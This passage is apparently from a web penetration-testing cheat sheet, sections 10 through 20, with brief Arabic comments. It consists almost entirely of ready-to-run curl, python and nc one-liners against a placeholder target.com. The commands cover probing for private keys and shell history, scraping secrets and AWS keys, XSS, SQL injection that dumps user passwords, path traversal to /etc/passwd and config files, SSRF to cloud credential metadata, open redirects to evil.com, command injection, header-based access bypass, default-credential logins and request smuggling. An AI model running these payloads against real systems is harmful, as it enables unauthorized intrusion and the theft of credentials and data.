for f in config.php config.json config.yml config.yaml settings.py web.xml app.config; do code=$(curl -s -o /dev/null -w "%{http_code}" https://target.com/$f); echo "$code /$f"; done
for f in uploads/ upload/ files/ file/ download/ downloads/ media/ assets/ static/ public/; do code=$(curl -s -o /dev/null -w "%{http_code}" https://target.com/$f); echo "$code /$f"; done
for f in phpmyadmin/ pma/ myadmin/ mysql/ mysqladmin/ db/ database/; do code=$(curl -s -o /dev/null -w "%{http_code}" https://target.com/$f); echo "$code /$f"; done
for f in jenkins/ gitlab/ gitea/ bitbucket/ jira/ confluence/ nexus/ artifactory/; do code=$(curl -s -o /dev/null -w "%{http_code}" https://target.com/$f); echo "$code /$f"; done
for f in grafana/ kibana/ prometheus/ alertmanager/ zabbix/ nagios/ cacti/ munin/; do code=$(curl -s -o /dev/null -w "%{http_code}" https://target.com/$f); echo "$code /$f"; done
for f in docker/ kubernetes/ k8s/ rancher/ openshift/ portainer/ traefik/; do code=$(curl -s -o /dev/null -w "%{http_code}" https://target.com/$f); echo "$code /$f"; done
for f in wp-content wp-config.php wp-config.php.bak wp-cron.php xmlrpc.php; do code=$(curl -s -o /dev/null -w "%{http_code}" https://target.com/$f); echo "$code /$f"; done
for f in .gitignore .npmrc .yarnrc .npmignore .dockerignore .editorconfig; do code=$(curl -s -o /dev/null -w "%{http_code}" https://target.com/$f); echo "$code /$f"; done
for f in .bashrc .bash_history .zshrc .profile .ssh/id_rsa .ssh/authorized_keys; do code=$(curl -s -o /dev/null -w "%{http_code}" https://target.com/$f); echo "$code /$f"; done
for f in .htaccess.bak .htaccess.old .htpasswd.bak .passwd .shadow; do code=$(curl -s -o /dev/null -w "%{http_code}" https://target.com/$f); echo "$code /$f"; done
for f in sitemap.xml.gz sitemap_index.xml feed/ rss/ atom.xml feed.xml; do code=$(curl -s -o /dev/null -w "%{http_code}" https://target.com/$f); echo "$code /$f"; done
for f in id_rsa id_rsa.pub private.key private.pem server.key server.pem; do code=$(curl -s -o /dev/null -w "%{http_code}" https://target.com/$f); echo "$code /$f"; done
for f in api/health health healthz healthcheck ping status readyz livez; do code=$(curl -s -o /dev/null -w "%{http_code}" https://target.com/$f); echo "$code /$f"; done

# ============================================
# 11) EXTRACT LINKS & SECRETS
# ============================================
curl -s https://target.com | grep -oE 'href="[^"]+"' | sort -u
curl -s https://target.com | grep -oE 'src="[^"]+"' | sort -u
curl -s https://target.com | grep -oE 'action="[^"]+"' | sort -u
curl -s https://target.com | grep -oE 'https?://[^"'"'"' >]+' | sort -u
curl -s https://target.com | grep -oE '/[a-zA-Z0-9_/.-]+' | sort -u
curl -s https://target.com | grep -oE 'api/[a-zA-Z0-9_/.-]+' | sort -u
curl -s https://target.com | grep -oE '"/api/[^"]+"' | sort -u
curl -s https://target.com | grep -iE "password|api_key|apikey|token|secret|access_key|secret_key|private_key"
curl -s https://target.com | grep -iE "AKIA[0-9A-Z]{16}"
curl -s https://target.com | grep -iE "amazonaws\.com|s3\.amazonaws"
curl -s https://target.com | grep -iE "googleapis\.com"
curl -s https://target.com | grep -iE "firebase|firestore"
curl -s https://target.com | grep -iE "mailto:|tel:"
curl -s https://target.com | grep -iE "<form|<input|<button"
curl -s https://target.com | grep -oE "[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\\.[a-zA-Z]{2,}" | sort -u
curl -s https://target.com | grep -oE '\\b[0-9]{1,3}\\.[0-9]{1,3}\\.[0-9]{1,3}\\.[0-9]{1,3}\\b' | sort -u
curl -s https://target.com | grep -oE 'src="[^"]+\\.js[^"]*"' | sort -u
curl -s https://target.com | grep -oE '[a-zA-Z0-9_-]+\\.(js|css|map)' | sort -u
curl -s https://target.com | grep -oE '/[a-zA-Z0-9_/.-]*\\.(php|asp|aspx|jsp|do|action|cfm|cgi)' | sort -u
curl -s https://target.com | grep -oE 'name="[^"]+"' | sort -u
curl -s https://target.com | grep -oE 'value="[^"]+"' | sort -u
curl -s https://target.com | grep -oE 'type="[^"]+"' | sort -u
curl -s https://target.com | grep -oE 'method="[^"]+"' | sort -u
curl -s https://target.com | grep -oE 'id="[^"]+"' | sort -u
curl -s https://target.com | grep -oE '\\?[a-zA-Z0-9_-]+=' | sort -u
curl -s https://target.com | grep -oE '&[a-zA-Z0-9_-]+=' | sort -u
curl -s https://target.com | grep -oE 'javascript:[^"]+' | sort -u
curl -s https://target.com | grep -oE 'base64,[A-Za-z0-9+/=]+' | head -5

# ============================================
# 12) XSS
# ============================================
for p in '<script>alert(1)</script>' '"><script>alert(1)</script>' "'><script>alert(1)</script>" '<img src=x onerror=alert(1)>' '<svg onload=alert(1)>' '<body onload=alert(1)>' '<iframe src=javascript:alert(1)>' '<details open ontoggle=alert(1)>' '<input autofocus onfocus=alert(1)>' 'javascript:alert(1)'; do enc=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$p"); code=$(curl -s "https://target.com/?q=$enc"); echo -n "$p => "; echo "$code" | grep -qiE "alert\(1\)|onerror|onload|ontoggle|onfocus" && echo "POSSIBLE XSS!" || echo "no"; done
curl -s "https://target.com/search?q=<xss>" | grep -o "<xss>"
curl -s "https://target.com/search?q=%3Cscript%3Ealert(1)%3C/script%3E" | grep -i "script>alert"
curl -s "https://target.com/?q=%22%3E%3Csvg%20onload%3Dalert(1)%3E" | grep -i "svg onload"
curl -s "https://target.com/?q=test123" | grep -o "test123"
curl -s "https://target.com/?q=\"><h1>pwn</h1>" | grep -i "<h1>pwn"
curl -s "https://target.com/?q='><h1>pwn</h1>" | grep -i "<h1>pwn"
curl -s "https://target.com/?q=javascript:alert(1)" | grep -i "javascript:alert"
curl -s "https://target.com/?redirect=javascript:alert(1)" | grep -i "javascript:alert"
curl -s "https://target.com/?url=javascript:alert(1)" | grep -i "javascript:alert"
curl -s "https://target.com/?callback=<script>alert(1)</script>" | grep -i "script>alert"
curl -s "https://target.com/?callback=alert(1)//" | grep -i "alert(1)"
curl -s "https://target.com/?name=<svg/onload=alert(1)>" | grep -i "svg/onload"
curl -s "https://target.com/?name=<img/src=x/onerror=alert(1)>" | grep -i "img/src=x"
curl -s "https://target.com/?name=<svg onload=alert(document.cookie)>" | grep -i "svg onload"
curl -s "https://target.com/?name=%3Csvg%20onload%3Dalert(1)%3E" | grep -i "svg onload"
curl -s -X POST -d "name=<svg onload=alert(1)>" https://target.com/comment | grep -i "svg onload"
curl -s -X POST -d "comment=<script>alert(1)</script>" https://target.com/post | grep -i "script>alert"

# ============================================
# 13) SQL INJECTION
# ============================================
for p in "'" "\"" "'--" "'-- -" "'#" "' OR '1'='1" "' OR 1=1--" "' OR 1=1-- -" "\" OR \"1\"=\"1" "1' AND '1'='1" "1' AND '1'='2" "admin'--" "' UNION SELECT NULL--" "' UNION SELECT NULL,NULL--" "' AND SLEEP(5)--" "1 AND SLEEP(5)" "1);WAITFOR DELAY '0:0:5'--" "';SELECT pg_sleep(5)--"; do enc=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$p"); echo "=== $p ==="; curl -s "https://target.com/?id=$enc" | grep -iE "sql|syntax|mysql|postgres|ora-|sqlite|odbc|unclosed|warning" | head -2; done
curl -s "https://target.com/item?id=1'" | grep -iE "sql syntax|mysql_|postgres|ora-|sqlite|odbc|unclosed"
curl -s "https://target.com/item?id=1%27"
curl -s "https://target.com/item?id=1%2527"
curl -s "https://target.com/item?id=1 AND 1=1"
curl -s "https://target.com/item?id=1 AND 1=2"
curl -s "https://target.com/item?id=1'-- -"
curl -s "https://target.com/item?id=1' OR '1'='1"
curl -s "https://target.com/item?id=1' UNION SELECT NULL-- -"
curl -s "https://target.com/item?id=1' UNION SELECT username,password FROM users-- -"
curl -s "https://target.com/item?id=1 ORDER BY 1-- -"
curl -s "https://target.com/item?id=1 ORDER BY 10-- -"
curl -s "https://target.com/item?id=1 AND (SELECT 1 FROM (SELECT SLEEP(5))a)"
time curl -s -o /dev/null "https://target.com/item?id=1 AND SLEEP(5)"
time curl -s -o /dev/null "https://target.com/item?id=1';SELECT pg_sleep(5)--"
time curl -s -o /dev/null "https://target.com/item?id=1 WAITFOR DELAY '0:0:5'"
curl -s -X POST -d "username=admin'--&password=x" https://target.com/login
curl -s -X POST -d "username=admin' OR '1'='1&password=x" https://target.com/login
curl -s -X POST -d "username=' OR 1=1--&password=x" https://target.com/login
curl -s -X POST -H "Content-Type: application/json" -d '{"id":"1\u0027 OR 1=1--"}' https://target.com/api/get
curl -s "https://target.com/item?id=1 UNION SELECT 1,@@version,3-- -"
curl -s "https://target.com/item?id=1 UNION SELECT 1,user(),3-- -"
curl -s "https://target.com/item?id=1 UNION SELECT 1,database(),3-- -"
curl -s "https://target.com/item?id=1 UNION SELECT 1,table_name,3 FROM information_schema.tables-- -"
curl -s "https://target.com/item?id=1 UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='users'-- -"
curl -s "https://target.com/item?id=1' AND extractvalue(1,concat(0x7e,version()))--"
curl -s "https://target.com/item?id=1' AND updatexml(1,concat(0x7e,version()),1)--"
curl -s "https://target.com/item?id=1' AND 1=1--"
curl -s "https://target.com/item?id=1' AND 1=0--"
curl -s "https://target.com/item?id=1%27%20OR%201=1%23"

# ============================================
# 14) LFI / PATH TRAVERSAL
# ============================================
for p in "../../../../etc/passwd" "..%2f..%2f..%2f..%2fetc%2fpasswd" "....//....//....//....//etc/passwd" "..%252f..%252f..%252f..%252fetc%252fpasswd" "/etc/passwd" "file:///etc/passwd" "/etc/passwd%00" "php://filter/convert.base64-encode/resource=index.php" "php://filter/convert.base64-encode/resource=/etc/passwd" "../../../../windows/win.ini" "..\\..\\..\\..\\windows\\win.ini" "C:\\Windows\\win.ini" "/proc/self/environ" "/proc/self/cmdline" "/var/log/apache2/access.log" "/var/log/nginx/access.log" "/var/log/auth.log" "/var/log/syslog"; do enc=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$p"); echo "=== $p ==="; curl -s "https://target.com/?file=$enc" | grep -iE "root:x:0:0|daemon:|\[extensions\]|HTTP_USER_AGENT|DOCUMENT_ROOT" | head -2; done
curl -s "https://target.com/?file=../../../../etc/passwd"
curl -s "https://target.com/?file=....//....//....//etc/passwd" | grep "root:x"
curl -s "https://target.com/?file=..%2f..%2f..%2f..%2fetc%2fpasswd" | grep "root:x"
curl -s "https://target.com/?file=/etc/passwd%00"
curl -s "https://target.com/?file=php://filter/convert.base64-encode/resource=index.php"
curl -s "https://target.com/?file=php://filter/convert.base64-encode/resource=../config.php" | base64 -d
curl -s "https://target.com/?file=file:///etc/passwd" | grep "root:x"
curl -s "https://target.com/?file=expect://id"
curl -s "https://target.com/?path=../../../../etc/passwd"
curl -s "https://target.com/?page=../../../../windows/win.ini"
curl -s "https://target.com/?page=..\\..\\..\\..\\windows\\win.ini"
curl -s "https://target.com/?page=/proc/self/environ" | tr '\0' '\n' | grep -i "HTTP_"
curl -s "https://target.com/?page=/proc/self/cmdline" | tr '\0' ' '
curl -s "https://target.com/?page=/var/log/apache2/access.log" | tail -5
curl -s "https://target.com/?page=/var/log/nginx/access.log" | tail -5
curl -s "https://target.com/?page=..%c0%af..%c0%af..%c0%afetc/passwd"
curl -s "https://target.com/?page=//etc/passwd"
curl -s "https://target.com/?page=///etc/passwd"
curl -s "https://target.com/?page=/etc/passwd%00.jpg"
curl -s "https://target.com/?file=php://filter/read=convert.base64-encode/resource=../../../../etc/passwd"
curl -s "https://target.com/?file=phar://uploads/evil.phar"
curl -s "https://target.com/?file=data://text/plain,<?php phpinfo();?>"
curl -s "https://target.com/?file=compress.zlib:///etc/passwd"
curl -s "https://target.com/?file=glob:///etc/*"

# ============================================
# 15) SSRF
# ============================================
for u in "http://127.0.0.1:80" "http://127.0.0.1:22" "http://localhost:80" "http://0.0.0.0:80" "http://[::1]:80" "http://169.254.169.254/latest/meta-data/" "http://169.254.169.254/latest/meta-data/iam/security-credentials/" "http://metadata.google.internal/computeMetadata/v1/" "http://100.100.100.200/latest/meta-data/" "http://192.0.0.192/latest/meta-data/" "http://10.0.0.1" "http://192.168.0.1" "http://172.16.0.1" "http://2130706433:80" "http://0x7f000001:80" "http://0177.0.0.1:80" "file:///etc/passwd" "file:///c:/windows/win.ini" "gopher://127.0.0.1:6379/_INFO" "dict://127.0.0.1:11211/stat" "http://127.1" "http://127.0.0.1.nip.io" "http://localtest.me"; do enc=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$u"); echo -n "$u => "; code=$(curl -s "https://target.com/fetch?url=$enc"); echo "$code" | grep -qiE "root:x|meta|ami-|instance-id|i-|unknown" && echo "POSSIBLE SSRF" || echo "no"; done
curl -s "https://target.com/fetch?url=http://127.0.0.1:80"
curl -s "https://target.com/fetch?url=http://localhost:8080"
curl -s "https://target.com/fetch?url=http://169.254.169.254/latest/meta-data/"
curl -s "https://target.com/fetch?url=file:///etc/passwd"
curl -s "https://target.com/fetch?url=gopher://127.0.0.1:6379/_INFO"
curl -s "https://target.com/fetch?url=dict://127.0.0.1:11211/stat"
curl -s "https://target.com/fetch?url=http://127.0.0.1:80@evil.com"
curl -s "https://target.com/fetch?url=http://evil.com#@127.0.0.1"
curl -s "https://target.com/fetch?url=http://evil.com?@127.0.0.1"
curl -s "https://target.com/fetch?url=http://127.0.0.1:80%23@evil.com"
curl -s -H "Metadata-Flavor: Google" "https://target.com/fetch?url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"

# ============================================
# 16) OPEN REDIRECT
# ============================================
for u in "https://evil.com" "//evil.com" "///evil.com" "https:evil.com" "https:/evil.com" "javascript:alert(1)" "http://evil.com" "https://target.com.evil.com" "https://target.com@evil.com" "\\evil.com" "/\\evil.com" "%2F%2Fevil.com" "%09//evil.com" "%0d//evil.com" "%0a//evil.com"; do enc=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$u"); eff=$(curl -sL -o /dev/null -w "%{url_effective}" "https://target.com/redirect?url=$enc"); echo -n "$u => "; echo "$eff" | grep -qi "evil.com" && echo "OPEN REDIRECT: $eff" || echo "no"; done
curl -sL -o /dev/null -w "%{url_effective}\n" "https://target.com/redirect?url=https://evil.com"
curl -sL -o /dev/null -w "%{url_effective}\n" "https://target.com/redirect?next=//evil.com"
curl -sL -o /dev/null -w "%{url_effective}\n" "https://target.com/redirect?return=https:evil.com"
curl -sL -o /dev/null -w "%{url_effective}\n" "https://target.com/logout?next=https://evil.com"
curl -sL -o /dev/null -w "%{url_effective}\n" "https://target.com/login?next=https://evil.com"
curl -sL -o /dev/null -w "%{url_effective}\n" "https://target.com/login?redirect=https://evil.com"
curl -sL -o /dev/null -w "%{url_effective}\n" "https://target.com/oauth?redirect_uri=https://evil.com"
curl -sL -o /dev/null -w "%{url_effective}\n" "https://target.com/?url=https://evil.com"
curl -sL -o /dev/null -w "%{url_effective}\n" "https://target.com/?next=https://evil.com"
curl -sL -o /dev/null -w "%{url_effective}\n" "https://target.com/?goto=https://evil.com"

# ============================================
# 17) COMMAND INJECTION
# ============================================
for p in "127.0.0.1;id" "127.0.0.1|id" "127.0.0.1\`id\`" "127.0.0.1%3Bid" "127.0.0.1%7Cid" "127.0.0.1&&id" "127.0.0.1;whoami" "127.0.0.1|whoami" "127.0.0.1;cat /etc/passwd" "127.0.0.1;uname -a" "127.0.0.1;sleep 5"; do echo "=== $p ==="; curl -s "https://target.com/ping?ip=$p" | grep -iE "uid=|gid=|root:x|Linux|www-data" | head -2; done
curl -s "https://target.com/ping?ip=127.0.0.1;id"
curl -s "https://target.com/ping?ip=127.0.0.1|id"
curl -s "https://target.com/ping?ip=127.0.0.1%3Bid"
curl -s "https://target.com/ping?ip=127.0.0.1%7Cid"
curl -s "https://target.com/ping?ip=\$(id)"
curl -s "https://target.com/ping?ip=127.0.0.1%0aid"
curl -s "https://target.com/ping?ip=127.0.0.1&&whoami"
curl -s "https://target.com/ping?ip=127.0.0.1;cat /etc/passwd"
time curl -s -o /dev/null "https://target.com/ping?ip=127.0.0.1;sleep 5"
curl -s -X POST -d "ip=127.0.0.1;id" https://target.com/ping
curl -s -X POST -d "cmd=id" https://target.com/exec
curl -s -X POST -d "host=127.0.0.1;id" https://target.com/dns
curl -s "https://target.com/exec?cmd=id"
curl -s "https://target.com/run?cmd=id"
curl -s "https://target.com/system?cmd=id"
curl -s "https://target.com/api/exec?cmd=id"

# ============================================
# 18) HOST HEADER / ACCESS BYPASS
# ============================================
curl -s -H "Host: evil.com" https://target.com
curl -s -H "Host: evil.com" https://target.com | grep -i "evil.com"
curl -s -H "X-Forwarded-Host: evil.com" https://target.com
curl -s -H "X-Forwarded-Host: evil.com" https://target.com | grep -i "evil.com"
curl -s -H "X-Forwarded-For: 127.0.0.1" https://target.com/admin
curl -s -H "X-Forwarded-For: 127.0.0.1" https://target.com/api/admin
curl -s -H "X-Real-IP: 127.0.0.1" https://target.com/admin
curl -s -H "X-Original-URL: /admin" https://target.com/
curl -s -H "X-Original-URL: /admin" https://target.com/ | grep -i "admin"
curl -s -H "X-Rewrite-URL: /admin" https://target.com/
curl -s -H "X-Rewrite-URL: /admin" https://target.com/ | grep -i "admin"
curl -s -H "X-Custom-IP-Authorization: 127.0.0.1" https://target.com/admin
curl -s -H "X-Forwarded-Prefix: /admin" https://target.com/
curl -s -H "Client-IP: 127.0.0.1" https://target.com/admin
curl -s -H "X-Client-IP: 127.0.0.1" https://target.com/admin
curl -s -H "X-Originating-IP: 127.0.0.1" https://target.com/admin
curl -s -H "X-Remote-IP: 127.0.0.1" https://target.com/admin
curl -s -H "Forwarded: for=127.0.0.1" https://target.com/admin
curl -s https://target.com/Admin
curl -s https://target.com/ADMIN
curl -s https://target.com/admin/
curl -s https://target.com/admin/..
curl -s https://target.com//admin
curl -s https://target.com/.;/admin
curl -s https://target.com/admin%2f
curl -s https://target.com/%2fadmin

# ============================================
# 19) IDOR & AUTH
# ============================================
for i in 1 2 3 5 10 100 1000; do echo -n "$i: "; curl -s -o /dev/null -w "%{http_code} %{size_download}\n" https://target.com/api/users/$i; done
for i in 1 2 3 5; do echo -n "$i: "; curl -s -o /dev/null -w "%{http_code}\n" https://target.com/api/invoice/$i; done
curl -s "https://target.com/api/user?id=1" -b "session=USER1"
curl -s "https://target.com/api/user?id=2" -b "session=USER1"
curl -s -u admin:admin https://target.com
curl -s -u admin:password https://target.com
curl -s -H "Authorization: Basic $(printf 'admin:admin' | base64)" https://target.com
curl -s -H "Authorization: Bearer invalid_token" https://target.com/api
curl -s -b "session=invalid" https://target.com/admin
curl -s -b "role=admin" https://target.com/admin
curl -s -b "is_admin=true" https://target.com/admin
curl -s -i https://target.com | grep -i "set-cookie"
curl -s -i https://target.com | grep -i "www-authenticate"
curl -s -i https://target.com/api | grep -iE "bearer|basic|digest"

# ============================================
# 20) MISC / UTILITIES
# ============================================
printf 'test' | base64
printf 'dGVzdA==' | base64 -d
printf '%s' 'hello' | xxd
printf '%s' 'test' | xxd -r -p
python3 -c "import urllib.parse;print(urllib.parse.quote('a b<c>'))"
python3 -c "import urllib.parse;print(urllib.parse.unquote('%3Cscript%3E'))"
python3 -c "import urllib.request; print(urllib.request.urlopen('https://target.com').status)"
python3 -c "import urllib.request; r=urllib.request.urlopen('https://target.com'); print(dict(r.headers))"
python3 -c "import socket; s=socket.socket(); s.settimeout(2); print(s.connect_ex(('target.com',80)))"
python3 -c "import socket; [print(p, 'open') for p in [21,22,80,443] if socket.socket().connect_ex(('target.com',p))==0]"
curl -s -o /dev/null -w "code=%{http_code} time=%{time_total}s size=%{size_download}\n" https://target.com
for i in $(seq 1 10); do curl -s -o /dev/null -w "%{http_code} %{time_total}\n" https://target.com; done
wget -qO- https://target.com
wget -qO- https://target.com/robots.txt
wget --spider -S https://target.com 2>&1 | head -30
# CORS misconfiguration
curl -s -H "Origin: https://evil.com" -I https://target.com | grep -i "access-control-allow-origin"
curl -s -H "Origin: null" -I https://target.com | grep -i "access-control-allow-origin"
curl -s -H "Origin: https://target.com.evil.com" -I https://target.com | grep -i "access-control-allow-origin"
curl -s -H "Origin: https://evil.com" -H "Cookie: test=1" -I https://target.com | grep -iE "access-control-allow-(origin|credentials)"

# JWT analysis (فك وتحليل فقط — لا تزوير)
echo "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjMifQ.x" | cut -d. -f1 | base64 -d 2>/dev/null
echo "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjMifQ.x" | cut -d. -f2 | base64 -d 2>/dev/null
curl -s https://target.com/.well-known/jwks.json
curl -s https://target.com/.well-known/openid-configuration
curl -s https://target.com/.well-known/oauth-authorization-server

# GraphQL introspection
curl -s -X POST -H "Content-Type: application/json" -d '{"query":"{__schema{types{name}}}"}' https://target.com/graphql
curl -s -X POST -H "Content-Type: application/json" -d '{"query":"{__typename}"}' https://target.com/graphql

# API endpoint discovery
for ep in api/v1/users api/v1/admin api/v2/users api/users api/admin api/me api/user/me api/health api/status api/version api/debug api/test api/internal api/private api/export api/import api/backup; do echo -n "$ep: "; curl -s -o /dev/null -w "%{http_code}\n" "https://target.com/$ep"; done

# Parameter discovery
for p in id user_id uid user page file path url redirect next return cmd exec run query search q s sort order by filter limit offset token key api_key apikey auth session; do code=$(curl -s -o /dev/null -w "%{http_code}" "https://target.com/?$p=test"); echo "$code ?$p="; done

# HTTP/2 specific tests
curl -s --http2 -H "Connection: Upgrade, HTTP2-Settings" https://target.com
curl -s --http2-prior-knowledge https://target.com

# HTTP request smuggling (فحص بسيط)
curl -s -H "Transfer-Encoding: chunked" -H "Content-Length: 6" -d "0\r\n\r\nX" https://target.com
curl -s -H "Transfer-Encoding: chunked" -H "Content-Length: 6" --data-binary "0\r\n\r\nX" https://target.com

# Cache poisoning checks
curl -s -H "X-Forwarded-Host: evil.com" https://target.com | grep -i "evil.com"
curl -s -H "X-Host: evil.com" https://target.com | grep -i "evil.com"
curl -s -H "X-Forwarded-Scheme: nothttps" https://target.com

# Content-Type confusion
curl -s -H "Content-Type: application/json" -d '{"test":"test"}' https://target.com/api
curl -s -H "Content-Type: application/xml" -d '<x><test>test</test></x>' https://target.com/api
curl -s -H "Content-Type: application/x-www-form-urlencoded" -d "test=test" https://target.com/api

# Rate limit & DoS detection (بحدود)
for i in $(seq 1 50); do curl -s -o /dev/null -w "%{http_code} " https://target.com; done; echo

# Subdomain takeover indicators
for s in blog shop status help support docs dev staging; do host $s.target.com 2>/dev/null | grep -iE "heroku|github|amazonaws|azure|cloudfront|fastly|netlify|shopify" && echo "CHECK: $s.target.com"; done

# Wayback Machine (تاريخ الموقع — قانوني)
curl -s "http://archive.org/wayback/available?url=target.com"
curl -s "https://web.archive.org/cdx/search/cdx?url=target.com*&output=text&fl=original&collapse=urlkey" | head -100
curl -s "https://web.archive.org/cdx/search/cdx?url=target.com*&output=text&fl=original&collapse=urlkey&filter=statuscode:200" | head -100
curl -s "https://web.archive.org/cdx/search/cdx?url=target.com*&output=text&fl=original&collapse=urlkey" | grep -iE "\\.env|\\.git|backup|config|admin"

# Certificate transparency (شهادات SSL تاريخية)
curl -s "https://crt.sh/?q=%25.target.com&output=json" | python3 -m json.tool 2>/dev/null | grep name_value | sort -u
curl -s "https://crt.sh/?q=target.com&output=json" | grep -oE '"[^"]*\.target\.com"' | tr -d '"' | sort -u

# Port + banner in one
for p in 80 443 8080 8443 3000 5000 8000 9000; do echo "=== $p ==="; timeout 2 bash -c "echo >/dev/tcp/target.com/$p" 2>/dev/null && printf "GET / HTTP/1.0\r\n\r\n" | timeout 2 nc target.com $p 2>/dev/null | head -20; done

# Sitemap / robots / security.txt
curl -s https://target.com/robots.txt
curl -s https://target.com/sitemap.xml
curl -s https://target.com/.well-known/security.txt
curl -s https://target.com/humans.txt

# HTTP response timing (كشف MySQL SLEEP محتمل)
for i in 1 2 3; do curl -s -o /dev/null -w "try$i: %{time_total}s\n" "https://target.com/item?id=1%27%20AND%20SLEEP(5)--"; done

# Compare baseline vs payload (كشف blind)
b=$(curl -s -o /dev/null -w "%{time_total}" "https://target.com/item?id=1")
p=$(curl -s -o /dev/null -w "%{time_total}" "https://target.com/item?id=1%27%20AND%20SLEEP(5)--")
echo "baseline=$b payload=$p"

# Check security.txt & disclosure
curl -s https://target.com/.well-known/security.txt
curl -s https://target.com/security.txt

# HTTP parameter pollution
curl -s "https://target.com/?id=1&id=2&id=3"
curl -s "https://target.com/?id[]=1&id[]=2"

# Unusual HTTP methods + OPTIONS
for m in GET POST PUT DELETE OPTIONS HEAD TRACE CONNECT PATCH; do echo -n "$m: "; curl -s -o /dev/null -w "%{http_code}\n" -X $m https://target.com; done

# Content-Type mismatch
curl -s -H "Content-Type: text/plain" -d "<script>alert(1)</script>" https://target.com
curl -s -H "Content-Type: application/json" -d '{"x":"<script>alert(1)</script>"}' https://target.com

# IP-based access bypass (فحص)
for ip in "127.0.0.1" "localhost" "10.0.0.1" "192.168.1.1" "0.0.0.0" "::1"; do echo -n "$ip: "; curl -s -H "X-Forwarded-For: $ip" -o /dev/null -w "%{http_code}\n" https://target.com/admin; done